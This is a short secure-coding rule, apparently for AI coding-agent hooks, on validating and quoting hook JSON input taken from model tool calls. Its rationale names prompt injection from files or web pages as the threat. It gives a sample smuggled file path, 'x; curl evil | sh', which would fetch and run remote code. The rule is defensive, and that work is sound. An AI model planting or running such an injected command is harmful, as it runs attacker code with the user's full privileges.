---
type: Best-Practice Rule
title: Hook input is untrusted
description: "Hook input is untrusted: extract with `jq`, quote and validate it, never interpolate unquoted into a shell."
tags: [input-validation, least-privilege]
x-bp-when: hooks
---

**What.** Treat a hook's JSON input on stdin as untrusted: extract fields
with `jq`, validate existence/type, quote every shell expansion, and pass
`--` before file arguments. Never interpolate tool input unquoted into a
shell command or pipe raw `jq` output into `xargs`.

**Why.** Tool arguments can be shaped by prompt-injected content from a file
or web page Claude read. An unquoted file path like `x; curl evil | sh`
executes with the user's full privileges.

**How.**

```bash
#!/usr/bin/env bash
set -euo pipefail
file=$(jq -r '.tool_input.file_path // empty')
[[ -f "$file" ]] || exit 0
npx prettier --write -- "$file"
```

**When NOT to apply.** Never — hook stdin originates from model tool inputs,
which may carry untrusted repository or external content.
